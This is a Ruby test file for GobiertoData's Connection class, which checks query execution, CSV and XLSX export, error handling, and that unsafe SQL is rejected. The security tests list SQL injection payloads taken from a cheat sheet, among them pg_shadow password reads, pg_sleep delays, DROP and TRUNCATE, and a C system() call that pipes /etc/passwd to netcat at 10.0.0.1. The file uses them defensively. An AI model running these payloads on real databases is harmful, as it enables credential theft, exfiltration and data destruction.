# frozen_string_literal: true

require "test_helper"

module GobiertoData
  class ConnectionTest < ActiveSupport::TestCase
    def site
      @site ||= sites(:madrid)
    end

    def site_with_module_disabled
      @site_with_module_disabled ||= sites(:santander)
    end

    def valid_connection_config
      @valid_connection_config ||= site.gobierto_data_settings.db_config
    end

    def invalid_connection_config
      @invalid_connection_config ||= { foo: :bar }
    end

    def test_execute_query_with_module_enabled
      result = Connection.execute_query(site, "SELECT COUNT(*) AS test_count FROM users")
      result = JSON.parse(result.to_json)

      assert_equal [{ "test_count" => 7 }], result
    end

    def test_execute_query_including_stats
      result = Connection.execute_query(site, "SELECT COUNT(*) AS test_count FROM users", include_stats: true)
      hash_result = JSON.parse(result.to_json)

      assert hash_result.has_key?("result")
      assert hash_result.has_key?("rows")
      assert hash_result.has_key?("duration")
      assert_equal [{ "test_count" => 7 }], hash_result["result"]
    end

    def test_execute_query_output_xlsx_with_dates
      sql = "SELECT CAST('2026-01-02' AS date) AS day, CAST('2026-01-02 03:04:05' AS timestamp) AS moment FROM users LIMIT 1"
      xlsx = Connection.execute_query_output_xlsx(site, sql, {})
      row = RubyXL::Parser.parse_buffer(xlsx).worksheets.first[1]

      assert_equal ["2026-01-02", "2026-01-02 03:04:05"], row.cells.map(&:value)
    end

    def test_execute_query_with_wrong_configuration
      module_settings = site.gobierto_data_settings
      module_settings.db_config = invalid_connection_config
      module_settings.save

      assert_raise ActiveRecord::AdapterNotSpecified do
        Connection.execute_query(site, "SELECT COUNT(*) AS test_count FROM users")
      end
    end

    def test_execute_query_with_error_in_query
      result = Connection.execute_query(site, "SELECT COUNT(*) FROM not_existing_table")
      hash_result = JSON.parse(result.to_json)

      assert hash_result.has_key?("errors")
      assert_match(/UndefinedTable/, hash_result["errors"].first["sql"])
    end

    def test_execute_query_with_output_csv
      result = Connection.execute_query_output_csv(site, "SELECT COUNT(*) AS test_count FROM users", {col_sep: ','})
      csv = CSV.parse(result, headers: true)
      assert_equal "7", csv[0]["test_count"]
    end

    def test_execute_query_with_output_csv_with_no_table_error
      result = Connection.execute_query_output_csv(site, "SELECT COUNT(*) FROM not_existing_table", {col_sep: ','})
      hash_result = JSON.parse(result.to_json)

      assert hash_result.has_key?("errors")
      assert_match(/ERROR:  relation \"not_existing_table\" does not exist/, hash_result["errors"].first["sql"])
    end

    def test_execute_query_with_output_csv_with_undefined_column_error
      result = Connection.execute_query_output_csv(site, "SELECT not_existing_column FROM users", {col_sep: ','})
      hash_result = JSON.parse(result.to_json)

      assert hash_result.has_key?("errors")
      assert_match(/ERROR:  column \"not_existing_column\" does not exist/, hash_result["errors"].first["sql"])
    end

    # Queries extracted from https://pentestmonkey.net/cheat-sheet/sql-injection/postgres-sql-injection-cheat-sheet
    def test_execute_query_with_output_csv_and_unsecure_query
      [
        "SELECT COUNT(*) FROM pg_sleep(10)",
        "SELECT pg_sleep(10)",
        "SELECT version() FROM users",
        "SELECT name from users UNION SELECT version()",
        "SELECT version()",
        "SELECT usename, passwd FROM pg_shadow",
        "SELECT current_database()" ,
        "CREATE OR REPLACE FUNCTION system(cstring) RETURNS int AS '/lib/libc.so.6', 'system' LANGUAGE 'C' STRICT; — privSELECT system('cat /etc/passwd | nc 10.0.0.1 8080');",
        "CREATE TABLE mytable (mycol text)",
        "INSERT INTO mytable(mycol) VALUES (1)",
        "SELECT inet_server_addr();",
        "SELECT current_setting('data_directory');",
        "SELECT country_code FROM delivery  union select null from pg_sleep(10);",
        "SELECT country_code FROM delivery where country_code='ES' union select  version()"
      ].each do |query|
        result = Connection.execute_query_output_csv(site, query, {col_sep: ','})
        hash_result = JSON.parse(result.to_json)

        assert hash_result.is_a?(Hash), query
        assert hash_result.has_key?("errors")
      end
    end

    def test_execute_query_does_not_allow_system_tables_nor_functions_in_any_part_of_the_query
      [
        "SELECT ROW((SELECT usename FROM pg_user LIMIT 1)) FROM users",
        "SELECT COUNT(*) FILTER (WHERE (SELECT true FROM pg_user LIMIT 1)) FROM users",
        "SELECT SUM(id) OVER (PARTITION BY (SELECT usename FROM pg_user LIMIT 1)) FROM users",
        "SELECT xmlelement(name a, (SELECT usename FROM pg_user LIMIT 1)) FROM users",
        "SELECT ROW((SELECT table_name FROM information_schema.tables LIMIT 1)) FROM users",
        "SELECT ROW(version()) FROM users",
        "SELECT query_to_xml('SELECT usename FROM pg_user', true, true, '') FROM users",
        "SELECT table_to_xml('pg_user', true, true, '') FROM users",
        "SELECT set_config('search_path', 'draft', false) FROM users",
        "SELECT pg_catalog.version() FROM users",
        "SELECT pg_catalog.pg_sleep(0) FROM users",
        "WITH names AS (SELECT usename FROM pg_user) SELECT usename FROM names, users",
        "SELECT name FROM users UNION SELECT usename FROM pg_user",
        "SELECT name FROM users, LATERAL (SELECT usename FROM pg_user) AS names",
        "SELECT name FROM users, LATERAL pg_sleep(0)",
        "SELECT name FROM users, ROWS FROM (pg_sleep(0), generate_series(1, 2)) AS numbers",
        "SELECT name FROM users GROUP BY GROUPING SETS ((name), ((SELECT usename FROM pg_user LIMIT 1)))",
        "SELECT JSON_VALUE((SELECT to_jsonb(usename) FROM pg_user LIMIT 1), '$') FROM users",
        "SELECT name FROM users, JSON_TABLE((SELECT to_jsonb(usename) FROM pg_user LIMIT 1), '$' COLUMNS (usename text PATH '$')) AS names",
        "SELECT name FROM users, XMLTABLE('/a' PASSING (SELECT usename::text::xml FROM pg_user LIMIT 1) COLUMNS usename text) AS names",
        "SELECT usename INTO names FROM pg_user",
        "COPY (SELECT usename FROM pg_user) TO STDOUT",
        "SELECT name FROM users; SELECT usename FROM pg_user"
      ].each do |query|
        result = Connection.execute_query(site, query)

        assert_equal({ errors: [{ sql: "Query not allowed" }] }, result, query)
      end
    end

    def test_read_queries_only_allow_one_statement_that_reads
      [
        "UPDATE users SET name = name",
        "UPDATE users SET name = name RETURNING name",
        "DELETE FROM users WHERE id = 0",
        "INSERT INTO users (name) SELECT name FROM users WHERE id = 0",
        "MERGE INTO users USING users AS source ON false WHEN MATCHED THEN DO NOTHING",
        "WITH changed AS (UPDATE users SET name = name RETURNING name) SELECT name FROM changed",
        "SELECT name FROM users WHERE id IN (SELECT id FROM users); SELECT name FROM users",
        "SELECT name FROM users; DO $$ BEGIN NULL; END $$",
        "SELECT name INTO copied_users FROM users",
        "CREATE TABLE copied_users AS SELECT name FROM users",
        "DROP TABLE users",
        "ALTER TABLE users RENAME TO copied_users",
        "TRUNCATE users",
        "LOCK TABLE users",
        "COPY users TO STDOUT",
        "COPY users TO PROGRAM 'true'",
        "GRANT SELECT ON users TO PUBLIC",
        "EXPLAIN DELETE FROM users WHERE id = 0",
        "EXPLAIN ANALYZE UPDATE users SET name = name",
        "EXPLAIN SELECT name FROM users; SELECT name FROM users"
      ].each do |query|
        Connection.stub(:with_site_database, ->(*, **) { flunk "It reached the database: #{query}" }) do
          assert_equal({ errors: [{ sql: "Query not allowed" }] }, Connection.execute_query(site, query), query)
          assert_equal({ errors: [{ sql: "Query not allowed" }] }, Connection.execute_query_output_csv(site, query, { col_sep: "," }), query)
        end
      end
    end

    def test_execute_query_allows_every_way_to_read
      [
        "SELECT name FROM users;",
        "SELECT name FROM users -- a comment; with a semicolon",
        "(SELECT name FROM users) UNION ALL (SELECT name FROM users) ORDER BY name LIMIT 1",
        "TABLE users",
        "WITH RECURSIVE numbers AS (SELECT 1 AS n FROM users UNION SELECT n + 1 FROM numbers WHERE n < 3) SELECT n FROM numbers",
        "SELECT 'DROP TABLE users; DELETE FROM users' AS text FROM users"
      ].each do |query|
        assert_kind_of PG::Result, Connection.execute_query(site, query), query
      end
    end

    def test_execute_query_allows_subqueries_in_any_part_of_the_query
      [
        "SELECT ROW((SELECT name FROM users LIMIT 1)) FROM users",
        "SELECT COUNT(*) FILTER (WHERE (SELECT true FROM users LIMIT 1)) FROM users",
        "WITH names AS (SELECT name FROM users) SELECT upper(name) FROM names",
        "SELECT name, RANK() OVER (ORDER BY id) FROM public.users",
        "SELECT CASE WHEN id > 1 THEN COALESCE(name, '') END FROM users WHERE id IN (SELECT id FROM users)",
        "EXPLAIN SELECT * FROM users"
      ].each do |query|
        assert_kind_of PG::Result, Connection.execute_query(site, query), query
      end
    end

    # PostgreSQL turns this syntax into calls to functions of pg_catalog
    def test_execute_query_allows_the_functions_with_their_own_syntax
      [
        "SELECT COUNT(*), EXTRACT(YEAR FROM created_at) AS year FROM users GROUP BY year",
        "SELECT TRIM(name), SUBSTRING(name FROM 1 FOR 2), POSITION('a' IN name) FROM users",
        "SELECT created_at AT TIME ZONE 'UTC' FROM users"
      ].each do |query|
        assert_kind_of PG::Result, Connection.execute_query(site, query), query
      end
    end

    def test_execute_query_with_module_disabled
      result = Connection.execute_query(site_with_module_disabled, "SELECT COUNT(*) FROM users")
      hash_result = JSON.parse(result.to_json)

      assert_equal [], hash_result
    end

    def test_test_connection_config_with_valid_config
      assert Connection.test_connection_config(valid_connection_config)
    end

    def test_test_connection_config_with_invalid_config
      assert_raises(Exception) { Connection.test_connection_config(invalid_connection_config) }
    end

    def test_queries_succeed_when_the_first_config_of_the_process_is_invalid
      Connection.remove_connection
      assert_raises(ActiveRecord::AdapterNotSpecified) { Connection.test_connection_config(invalid_connection_config) }

      assert Connection.test_connection_config(valid_connection_config)
    end

    def test_queries_with_the_same_config_reuse_the_connection_pool
      Connection.execute_query(site, "SELECT COUNT(*) FROM users")
      pool = Connection.connection_pool

      Connection.execute_query(site, "SELECT COUNT(*) FROM users")

      assert_same pool, Connection.connection_pool
    end

    def test_draft_queries_do_not_change_the_search_path_of_later_queries
      Connection.execute_query(site, "SELECT COUNT(*) FROM users", include_draft: true)
      Connection.execute_query(site, "SELECT COUNT(*) FROM users")

      refute_includes Connection.connection.select_value("SHOW search_path"), "draft"
    end

    def test_queries_after_a_failed_query_succeed
      Connection.execute_query(site, "SELECT COUNT(*) FROM not_existing_table")
      result = Connection.execute_query(site, "SELECT COUNT(*) AS test_count FROM users")

      refute_kind_of Hash, result, result.to_s
      assert_equal User.count, result.first["test_count"]
    end
  end
end
